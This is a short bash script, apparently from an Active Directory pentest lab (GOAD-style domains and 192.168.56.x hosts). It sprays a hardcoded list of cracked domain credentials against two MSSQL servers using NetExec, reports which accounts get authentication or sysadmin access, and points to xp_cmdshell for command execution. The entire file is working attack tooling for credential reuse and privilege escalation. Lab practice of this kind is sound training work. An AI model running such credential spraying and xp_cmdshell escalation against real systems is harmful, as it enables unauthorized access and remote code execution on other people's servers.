#!/usr/bin/env bash
# Probe MSSQL on castelblack (north) and braavos (essos) with every cracked
# credential. Reports authentication + any sysadmin / xp_cmdshell access.

set -u

CREDS=(
  "north.sevenkingdoms.local:brandon.stark:iseedeadpeople"
  "north.sevenkingdoms.local:jon.snow:iknownothing"
  "essos.local:missandei:fr3edom"
)
TARGETS=(192.168.56.22 192.168.56.23)

for cred in "${CREDS[@]}"; do
  d=${cred%%:*}; rest=${cred#*:}
  u=${rest%%:*}; p=${rest#*:}
  echo
  echo "==================  $u @ $d  =================="
  for ip in "${TARGETS[@]}"; do
    nxc mssql "$ip" -u "$u" -p "$p" -d "$d" 2>&1 | grep -E "MSSQL\s+\S+\s+1433" | head -2
  done
done

echo
echo "[*] If any showed (Pwn3d!), try xp_cmdshell with that user."
